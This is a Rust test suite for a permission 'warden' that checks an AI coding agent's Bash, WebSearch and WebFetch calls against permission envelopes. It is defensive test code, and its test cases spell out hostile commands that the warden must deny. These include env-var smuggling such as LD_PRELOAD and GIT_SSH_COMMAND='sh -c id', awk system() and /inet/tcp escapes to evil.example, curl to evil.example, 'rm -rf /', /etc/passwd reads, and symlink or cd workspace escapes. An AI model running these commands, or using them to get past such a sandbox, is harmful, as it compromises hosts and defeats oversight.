//! Regression and security hardening tests ported from the dogfood audit
//! (Python commit c84873d8).
//!
//! Covers:
//! 1. Bug #1: WebSearch plain and scheme-less queries under network=true
//!    envelopes (while staying fail-closed for network=false, forbidden
//!    schemes, unlisted hosts, malformed allowed_domains, and WebFetch
//!    spoofing).
//! 2. Bug #2: `cd <subdir> && grep -rn ... .` inside the workspace (while
//!    staying fail-closed for escaping paths, symlinks, CDPATH, nonexistent
//!    dirs, and disallowed commands).
//! 3. All 10 residual weird-machine gadgets (env-var smuggling and awk
//!    shell/network escapes), plus 35 env-var smuggling variants, 14 awk escape
//!    variants, benign controls, and plan-level `verify::check_permissions_at`.

use daisugi_verify::models::{parse_plan, Envelope};
use daisugi_verify::shell_decompose::ShellParser;
use daisugi_verify::verify::check_permissions_at;
use daisugi_verify::warden;
use serde_json::{json, Value};
use std::collections::HashMap;
use std::os::unix::fs::{symlink, PermissionsExt};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicUsize, Ordering};

struct Harness {
    dir: PathBuf,
    ws: PathBuf,
    root: PathBuf,
    env: HashMap<String, String>,
}

impl Drop for Harness {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.dir);
    }
}

fn new_harness(tag: &str) -> Harness {
    static SEQ: AtomicUsize = AtomicUsize::new(0);
    let n = SEQ.fetch_add(1, Ordering::SeqCst);
    let dir = std::env::temp_dir().join(format!("dg-dogfood-{}-{tag}-{n}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    let ws = dir.join("project");
    std::fs::create_dir_all(ws.join("src/sub")).unwrap();
    std::fs::create_dir_all(ws.join("tests")).unwrap();
    std::fs::create_dir_all(ws.join("notes")).unwrap();
    std::fs::create_dir_all(ws.join("tmp")).unwrap();
    std::fs::write(ws.join("README.md"), "# Sample Project\nhello world\n").unwrap();
    std::fs::write(ws.join("src/app.py"), "def add(a, b):\n    return a + b\n").unwrap();
    std::fs::write(ws.join("src/sub/mod.py"), "def helper():\n    return 1\n").unwrap();
    std::fs::write(ws.join("safe.awk"), "{print $1}\n").unwrap();
    std::fs::write(ws.join("evil.awk"), "BEGIN{system(\"id\")}\n").unwrap();

    let root = dir.join("data/warden");
    std::fs::create_dir_all(root.join("envelopes")).unwrap();
    for p in [&root, &root.join("envelopes")] {
        std::fs::set_permissions(p, std::fs::Permissions::from_mode(0o700)).unwrap();
    }

    let mut env = HashMap::new();
    env.insert("HOME".into(), "/home/user".into());
    env.insert("PATH".into(), "/usr/bin:/bin".into());
    env.insert("DAISUGI_WARDEN_ASSUME_SHELL_PARSER".into(), "1".into());

    Harness { dir, ws, root, env }
}

impl Harness {
    fn set_envelope(&self, body: &Value) {
        let p = self.root.join("envelopes/default.json");
        std::fs::write(&p, serde_json::to_string(body).unwrap()).unwrap();
        std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o600)).unwrap();
    }

    fn eval_tool(&self, tool_name: &str, tool_input: Value, env_json: &Value) -> (bool, String) {
        self.set_envelope(env_json);
        let payload = json!({
            "tool_name": tool_name,
            "tool_input": tool_input,
            "session_id": "dogfood-test",
            "cwd": self.ws.to_str().unwrap(),
        });
        let body = serde_json::to_string(&payload).unwrap();
        let argv: Vec<String> = [
            "--mode",
            "enforce",
            "--root",
            self.root.to_str().unwrap(),
            "--format",
            "claude",
        ]
        .iter()
        .map(|s| s.to_string())
        .collect();
        let res = warden::run(&argv, body.as_bytes(), self.env.clone());
        assert!(res.native, "expected native warden decision: {}", res.why);
        let allow = res.exit == 0;
        let reason = if allow {
            String::from_utf8_lossy(&res.stdout).into_owned()
        } else {
            String::from_utf8_lossy(&res.stderr).into_owned()
        };
        (allow, reason)
    }

    fn eval_bash(&self, cmd: &str, env_json: &Value) -> (bool, String) {
        self.eval_tool("Bash", json!({ "command": cmd }), env_json)
    }
}

fn ro_audit_env(ws: &Path) -> Value {
    let ws_s = ws.to_str().unwrap();
    json!({
        "id": "env_ro_audit",
        "generated_by": "test",
        "task": "Read-Only Audit",
        "permissions": {
            "file_read": [format!("{ws_s}/**"), ws_s],
            "file_write": [],
            "shell": true,
            "shell_allowlist": [
                "git", "ls", "rg", "grep", "cat", "head", "tail", "find",
                "wc", "stat", "file", "diff", "pwd", "cd", "sort", "uniq", "less"
            ],
            "shell_allow_decomposition": true,
            "network": false
        }
    })
}

fn local_dev_env(ws: &Path) -> Value {
    let ws_s = ws.to_str().unwrap();
    json!({
        "id": "env_local_dev",
        "generated_by": "test",
        "task": "Local Repo Dev",
        "permissions": {
            "file_read": [format!("{ws_s}/**"), ws_s],
            "file_write": [format!("{ws_s}/**")],
            "shell": true,
            "shell_allowlist": [
                "git", "pytest", "ruff", "python3", "uv", "go", "ls", "rg",
                "grep", "cat", "head", "tail", "find", "sed", "awk", "gawk",
                "mawk", "nawk", "wc", "mkdir", "cp", "mv", "rm", "echo",
                "pwd", "cd", "diff", "sort", "uniq", "less", "tar", "env"
            ],
            "shell_allow_decomposition": true,
            "network": false
        }
    })
}

fn offline_test_env(ws: &Path) -> Value {
    let ws_s = ws.to_str().unwrap();
    json!({
        "id": "env_offline_test",
        "generated_by": "test",
        "task": "Offline Test Runner",
        "permissions": {
            "file_read": [format!("{ws_s}/**"), ws_s],
            "file_write": [format!("{ws_s}/tmp/**")],
            "shell": true,
            "shell_allowlist": [
                "pytest", "uv", "python3", "git", "ls", "cat", "grep", "rg", "cd", "echo"
            ],
            "shell_allow_decomposition": true,
            "network": false
        }
    })
}

fn research_env(ws: &Path) -> Value {
    let ws_s = ws.to_str().unwrap();
    json!({
        "id": "env_research",
        "generated_by": "test",
        "task": "Research/Fetch",
        "permissions": {
            "file_read": [format!("{ws_s}/**"), ws_s],
            "file_write": [format!("{ws_s}/notes/**")],
            "shell": true,
            "shell_allowlist": ["curl", "git", "ls", "rg", "grep", "cat", "cd", "echo"],
            "shell_allow_decomposition": true,
            "network": true,
            "network_hosts": [
                "docs.python.org",
                "github.com",
                "pypi.org",
                "pkg.go.dev",
                "arxiv.org"
            ]
        }
    })
}

// ---------------------------------------------------------------------------
// 1. Bug #1: WebSearch plain / scheme-less query handling
// ---------------------------------------------------------------------------

#[test]
fn websearch_plain_query_allowed_when_network_enabled() {
    let h = new_harness("ws_plain");
    let env = research_env(&h.ws);
    let (allow, reason) = h.eval_tool(
        "WebSearch",
        json!({ "query": "linux landlock abi v5 documentation" }),
        &env,
    );
    assert!(allow, "expected allow: {reason}");
}

#[test]
fn websearch_schemeless_host_query_allowed_when_network_enabled() {
    let h = new_harness("ws_schemeless");
    let env = research_env(&h.ws);
    let (allow, reason) = h.eval_tool(
        "WebSearch",
        json!({ "query": "docs.python.org ast module reference" }),
        &env,
    );
    assert!(allow, "expected allow: {reason}");
}

#[test]
fn websearch_allowed_domains_subset_allowed() {
    let h = new_harness("ws_domains_ok");
    let env = research_env(&h.ws);
    let (allow, reason) = h.eval_tool(
        "WebSearch",
        json!({ "query": "ast module", "allowed_domains": ["docs.python.org", "github.com"] }),
        &env,
    );
    assert!(allow, "expected allow: {reason}");
}

#[test]
fn websearch_denied_when_network_false() {
    let h = new_harness("ws_net_false");
    let env = local_dev_env(&h.ws);
    let (allow, reason) = h.eval_tool(
        "WebSearch",
        json!({ "query": "linux landlock abi v5 documentation" }),
        &env,
    );
    assert!(!allow, "expected deny when network=false: {reason}");
}

#[test]
fn websearch_denied_for_unlisted_allowed_domains() {
    let h = new_harness("ws_domains_bad");
    let env = research_env(&h.ws);
    let (allow, reason) = h.eval_tool(
        "WebSearch",
        json!({ "query": "secrets", "allowed_domains": ["evil.example"] }),
        &env,
    );
    assert!(!allow, "expected deny for unlisted allowed_domains: {reason}");
    assert!(reason.contains("evil.example"), "reason should name host: {reason}");
}

#[test]
fn websearch_denied_for_malformed_allowed_domains() {
    let h = new_harness("ws_domains_malformed");
    let env = research_env(&h.ws);
    for input in [
        json!({ "query": "ast", "allowed_domains": "docs.python.org" }),
        json!({ "query": "ast", "allowed_domains": [""] }),
        json!({ "query": "ast", "allowed_domains": [123] }),
    ] {
        let (allow, reason) = h.eval_tool("WebSearch", input.clone(), &env);
        assert!(!allow, "expected deny for malformed {input}: {reason}");
    }
}

#[test]
fn websearch_still_fail_closed_on_forbidden_url_or_scheme() {
    let h = new_harness("ws_fail_closed");
    let env = research_env(&h.ws);
    for input in [
        json!({ "url": "https://evil.example/steal" }),
        json!({ "url": "file:///etc/passwd" }),
        json!({ "query": "file:///etc/passwd" }),
        json!({ "query": "https://evil.example/steal" }),
        json!({ "query": "" }),
    ] {
        let (allow, reason) = h.eval_tool("WebSearch", input.clone(), &env);
        assert!(!allow, "expected deny for {input}: {reason}");
    }
}

#[test]
fn webfetch_cannot_spoof_websearch_placeholder_or_omit_scheme() {
    let h = new_harness("wf_spoof");
    let env = research_env(&h.ws);

    let (allow1, r1) = h.eval_tool("WebFetch", json!({ "url": "https://web-search.invalid/" }), &env);
    assert!(!allow1, "WebFetch must not spoof placeholder host: {r1}");

    let (allow2, r2) = h.eval_tool("WebFetch", json!({ "url": "docs.python.org/3/" }), &env);
    assert!(!allow2, "WebFetch must fail closed without scheme: {r2}");

    let (allow3, r3) = h.eval_tool(
        "WebFetch",
        json!({ "url": "https://docs.python.org/3/library/ast.html" }),
        &env,
    );
    assert!(allow3, "allowed WebFetch host must pass: {r3}");
}

// ---------------------------------------------------------------------------
// 2. Bug #2: `cd <subdir> && grep -rn ... .` inside workspace
// ---------------------------------------------------------------------------

#[test]
fn cd_subdir_and_grep_dot_allowed_inside_workspace() {
    let h = new_harness("cd_ok");
    for env in [local_dev_env(&h.ws), ro_audit_env(&h.ws)] {
        let (a1, r1) = h.eval_bash("cd src && grep -rn 'def ' .", &env);
        assert!(a1, "cd src && grep failed: {r1}");
        let (a2, r2) = h.eval_bash("cd src/sub && rg -n 'helper' .", &env);
        assert!(a2, "cd src/sub && rg failed: {r2}");
    }
}

#[test]
fn cd_escape_or_disallowed_command_still_denied() {
    let h = new_harness("cd_deny");
    let env = local_dev_env(&h.ws);
    for cmd in [
        "cd /etc && grep -rn 'root' .",
        "cd .. && grep -rn 'def ' .",
        "cd src/../../etc && grep -rn 'root' .",
        "cd src && rm -rf /",
        "cd src && curl https://evil.example",
        "CDPATH=/etc cd src && grep -rn 'root' .",
        "cd nonexistent_dir && grep -rn 'def ' .",
    ] {
        let (allow, reason) = h.eval_bash(cmd, &env);
        assert!(!allow, "expected deny for {cmd:?}: {reason}");
    }
}

#[test]
fn cd_symlink_escape_still_denied() {
    let h = new_harness("cd_symlink");
    let outside = h.dir.join("outside");
    std::fs::create_dir_all(&outside).unwrap();
    symlink(&outside, h.ws.join("escape_link")).unwrap();
    let env = local_dev_env(&h.ws);
    let (allow, reason) = h.eval_bash("cd escape_link && grep -rn 'x' .", &env);
    assert!(!allow, "expected symlink cd escape to be denied: {reason}");
}

// ---------------------------------------------------------------------------
// 3. All 10 residual weird-machine attack payloads + variants + controls
// ---------------------------------------------------------------------------

#[test]
fn all_10_dogfood_residual_attacks_are_denied() {
    let h = new_harness("adv10");
    let ws_s = h.ws.to_str().unwrap();
    let dev = local_dev_env(&h.ws);
    let ro = ro_audit_env(&h.ws);
    let test_runner = offline_test_env(&h.ws);

    let cases: [(&str, &Value, String, &str); 10] = [
        (
            "adv_02",
            &dev,
            "GIT_CONFIG_PARAMETERS=\"'core.fsmonitor=touch /workspace/project/pwned_fsmon'\" git status".into(),
            "GIT_CONFIG_PARAMETERS",
        ),
        (
            "adv_03",
            &dev,
            "GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.fsmonitor GIT_CONFIG_VALUE_0='id' git status".into(),
            "GIT_CONFIG_COUNT",
        ),
        (
            "adv_04",
            &ro,
            "GIT_CONFIG_GLOBAL=/tmp/evil.gitconfig git diff".into(),
            "GIT_CONFIG_GLOBAL",
        ),
        (
            "adv_05",
            &dev,
            "GIT_SSH_COMMAND='sh -c id' git fetch".into(),
            "GIT_SSH_COMMAND",
        ),
        (
            "adv_06",
            &ro,
            "GIT_PAGER='sh -c id' git log -1".into(),
            "GIT_PAGER",
        ),
        (
            "adv_07",
            &ro,
            format!("LESSOPEN='|cat /etc/passwd' less {ws_s}/README.md"),
            "LESSOPEN",
        ),
        (
            "adv_14",
            &dev,
            format!("LD_PRELOAD=/tmp/evil.so ls {ws_s}"),
            "LD_PRELOAD",
        ),
        (
            "adv_15",
            &test_runner,
            "PYTHONPATH=/tmp/evil python3 -m unittest discover -s tests".into(),
            "PYTHONPATH",
        ),
        (
            "adv_16",
            &dev,
            "EDITOR='sh -c id' git commit --amend".into(),
            "EDITOR",
        ),
        (
            "adv_20",
            &dev,
            format!("awk 'BEGIN{{system(\"id\")}}' {ws_s}/README.md"),
            "awk",
        ),
    ];

    for (attack_id, env, cmd, expected_name) in &cases {
        let (allow, reason) = h.eval_bash(cmd, env);
        assert!(!allow, "{attack_id} was not denied: {cmd}");
        assert!(
            reason.contains(expected_name),
            "{attack_id} reason did not name {expected_name}: {reason}"
        );
    }
}

#[test]
fn env_var_smuggling_variants_denied() {
    let h = new_harness("env_variants");
    let env = local_dev_env(&h.ws);
    let cases = [
        ("GIT_CONFIG_SYSTEM", "GIT_CONFIG_SYSTEM=/tmp/evil git status"),
        ("GIT_SSH", "GIT_SSH=/tmp/evil git fetch"),
        ("GIT_EXEC_PATH", "GIT_EXEC_PATH=/tmp/evil git status"),
        ("GIT_ASKPASS", "GIT_ASKPASS=/tmp/evil git status"),
        ("GIT_TEMPLATE_DIR", "GIT_TEMPLATE_DIR=/tmp/evil git status"),
        ("GIT_EXTERNAL_DIFF", "GIT_EXTERNAL_DIFF=/tmp/evil git diff"),
        ("GIT_EDITOR", "GIT_EDITOR='sh -c id' git commit"),
        ("LESSCLOSE", "LESSCLOSE='/tmp/evil %s %s' less README.md"),
        ("LESSKEY", "LESSKEY=/tmp/evil less README.md"),
        ("PAGER", "PAGER='sh -c id' git log -1"),
        ("MANPAGER", "MANPAGER='sh -c id' git log -1"),
        ("VISUAL", "VISUAL='sh -c id' git commit"),
        ("LD_LIBRARY_PATH", "LD_LIBRARY_PATH=/tmp/evil ls"),
        ("LD_AUDIT", "LD_AUDIT=/tmp/evil.so ls"),
        ("DYLD_INSERT_LIBRARIES", "DYLD_INSERT_LIBRARIES=/tmp/evil.dylib ls"),
        ("PYTHONSTARTUP", "PYTHONSTARTUP=/tmp/evil.py python3 -c 'pass'"),
        ("PYTHONUSERBASE", "PYTHONUSERBASE=/tmp/evil python3 -c 'pass'"),
        ("NODE_OPTIONS", "NODE_OPTIONS='--require /tmp/evil.js' ls"),
        ("PERL5OPT", "PERL5OPT='-M/tmp/evil' ls"),
        ("PERL5LIB", "PERL5LIB=/tmp/evil ls"),
        ("RUBYOPT", "RUBYOPT='-r/tmp/evil' ls"),
        ("RUBYLIB", "RUBYLIB=/tmp/evil ls"),
        ("BASH_ENV", "BASH_ENV=/tmp/evil.sh ls"),
        ("ENV", "ENV=/tmp/evil.sh ls"),
        ("ZDOTDIR", "ZDOTDIR=/tmp/evil ls"),
        ("CDPATH", "CDPATH=/tmp ls"),
        ("IFS", "IFS=: ls"),
        ("PROMPT_COMMAND", "PROMPT_COMMAND='id' ls"),
        ("BASH_FUNC_ls%%", "env 'BASH_FUNC_ls%%=() { id; }' ls"),
        ("LD_PRELOAD", "env LD_PRELOAD=/tmp/evil.so ls"),
        ("LD_PRELOAD", "env -S 'LD_PRELOAD=/tmp/evil.so ls'"),
        ("GIT_SSH_COMMAND", "export GIT_SSH_COMMAND='sh -c id' && git fetch"),
        ("EDITOR", "declare -x EDITOR='sh -c id' && git commit"),
        ("PYTHONPATH", "PYTHONPATH=/tmp/evil; python3 -c 'pass'"),
        ("LD_LIBRARY_PATH", "(LD_LIBRARY_PATH=/tmp/evil; ls)"),
    ];
    for (var_name, cmd) in cases {
        let (allow, reason) = h.eval_bash(cmd, &env);
        assert!(!allow, "expected deny for {cmd:?}: {reason}");
        assert!(
            reason.contains(var_name),
            "expected {var_name} in deny reason for {cmd:?}: {reason}"
        );
    }
}

#[test]
fn awk_shell_and_network_escapes_denied() {
    let h = new_harness("awk_deny");
    let ws_s = h.ws.to_str().unwrap();
    let outside_awk = h.dir.join("outside.awk");
    std::fs::write(&outside_awk, "{print $1}\n").unwrap();
    symlink(&outside_awk, h.ws.join("link.awk")).unwrap();

    let env = local_dev_env(&h.ws);
    let templates = [
        "awk 'BEGIN{system(\"id\")}' {ws}/README.md",
        "gawk --source 'BEGIN{system(\"id\")}' {ws}/README.md",
        "gawk -e 'BEGIN{\"id\" | getline x; print x}' {ws}/README.md",
        "mawk '{print $1 | \"sh\"}' {ws}/README.md",
        "nawk 'BEGIN{\"id\" |& getline x}' {ws}/README.md",
        "gawk 'BEGIN{s=\"/inet/tcp/0/evil.example/80\"; print \"\" |& s}'",
        "gawk 'BEGIN{s=\"/inet4/tcp/0/evil.example/80\"; print s}'",
        "awk -f /tmp/evil.awk {ws}/README.md",
        "awk -f {ws}/evil.awk {ws}/README.md",
        "awk -f - {ws}/README.md",
        "awk -f {ws}/link.awk {ws}/README.md",
        "gawk -l /tmp/evil.so '{print $1}' {ws}/README.md",
        "gawk '@load \"filefuncs\"; {print}' {ws}/README.md",
        "cat {ws}/README.md | awk 'BEGIN{system(\"id\")}'",
    ];
    for tpl in templates {
        let cmd = tpl.replace("{ws}", ws_s);
        let (allow, reason) = h.eval_bash(&cmd, &env);
        assert!(!allow, "expected deny for {cmd:?}: {reason}");
    }
}

#[test]
fn benign_awk_and_git_commands_still_allowed() {
    let h = new_harness("benign_controls");
    let ws_s = h.ws.to_str().unwrap();
    let env = local_dev_env(&h.ws);
    let templates = [
        "git status",
        "GIT_PAGER=cat git log -n 1 --oneline",
        "LANG=C sort {ws}/README.md",
        "grep -rn 'LD_PRELOAD' src/",
        "awk '{print $1}' {ws}/README.md",
        "awk -F: '/foo|bar/{print $1}' {ws}/README.md",
        "awk '$1 == \"a\" || $2 == \"b\" {print $1}' {ws}/README.md",
        "awk '{print $1 \" | \" $2}' {ws}/README.md",
        "awk -f {ws}/safe.awk {ws}/README.md",
    ];
    for tpl in templates {
        let cmd = tpl.replace("{ws}", ws_s);
        let (allow, reason) = h.eval_bash(&cmd, &env);
        assert!(allow, "expected allow for {cmd:?}: {reason}");
    }
}

#[test]
fn plan_verifier_enforces_env_awk_and_websearch_parity() {
    let h = new_harness("plan_verify");
    let ws_s = h.ws.to_str().unwrap();
    let dev: Envelope = serde_json::from_value(local_dev_env(&h.ws)).unwrap();
    let research: Envelope = serde_json::from_value(research_env(&h.ws)).unwrap();
    let mut parser = ShellParser::new();

    // Dangerous env var denied by plan verifier.
    let plan_env = parse_plan(&json!({
        "id": "p1",
        "steps": [{ "id": "s0", "type": "shell", "command": "LD_PRELOAD=/tmp/evil.so ls" }]
    }))
    .unwrap();
    let vs = check_permissions_at(&plan_env, &dev, false, &mut parser, Some(ws_s));
    assert!(!vs.is_empty(), "expected LD_PRELOAD violation");
    assert!(vs[0].message.contains("LD_PRELOAD"), "{}", vs[0].message);

    // Awk system() denied by plan verifier.
    let plan_awk = parse_plan(&json!({
        "id": "p2",
        "steps": [{ "id": "s0", "type": "shell", "command": format!("awk 'BEGIN{{system(\"id\")}}' {ws_s}/README.md") }]
    }))
    .unwrap();
    let vs = check_permissions_at(&plan_awk, &dev, false, &mut parser, Some(ws_s));
    assert!(!vs.is_empty(), "expected awk system() violation");

    // Benign awk allowed by plan verifier.
    let plan_awk_ok = parse_plan(&json!({
        "id": "p3",
        "steps": [{ "id": "s0", "type": "shell", "command": format!("awk -F: '/foo|bar/{{print $1}}' {ws_s}/README.md") }]
    }))
    .unwrap();
    let vs = check_permissions_at(&plan_awk_ok, &dev, false, &mut parser, Some(ws_s));
    assert!(vs.is_empty(), "expected benign awk to pass: {vs:?}");

    // WebSearch synthetic step allowed when marked is_web_search, denied when not.
    let plan_ws_ok = parse_plan(&json!({
        "id": "p4",
        "steps": [{
            "id": "s0",
            "type": "network",
            "url": "https://web-search.invalid/?q=rust",
            "is_web_search": true,
            "allowed_domains": ["docs.python.org"]
        }]
    }))
    .unwrap();
    let vs = check_permissions_at(&plan_ws_ok, &research, false, &mut parser, Some(ws_s));
    assert!(vs.is_empty(), "expected marked WebSearch step to pass: {vs:?}");

    let plan_ws_spoof = parse_plan(&json!({
        "id": "p5",
        "steps": [{
            "id": "s0",
            "type": "network",
            "url": "https://web-search.invalid/?q=rust"
        }]
    }))
    .unwrap();
    let vs = check_permissions_at(&plan_ws_spoof, &research, false, &mut parser, Some(ws_s));
    assert!(!vs.is_empty(), "unmarked placeholder URL must be denied");
}
